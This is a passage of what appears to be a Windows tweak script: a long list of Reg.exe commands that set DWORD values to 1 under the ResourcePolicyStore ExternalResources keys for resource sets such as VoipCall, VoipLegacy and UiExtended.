Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "SpeechRecognition" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Vibrator" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "CanSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiExtended" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiOverlay" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiOverlay" /v "CanSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\UiOverlay" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipBackground" /v "Vibrator" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Camera" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "Vibrator" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipCall" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Camera" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "Vibrator" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\VoipLegacy" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\WebAuthSignIn" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\WebAuthSignIn" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\WebAuthSignIn" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
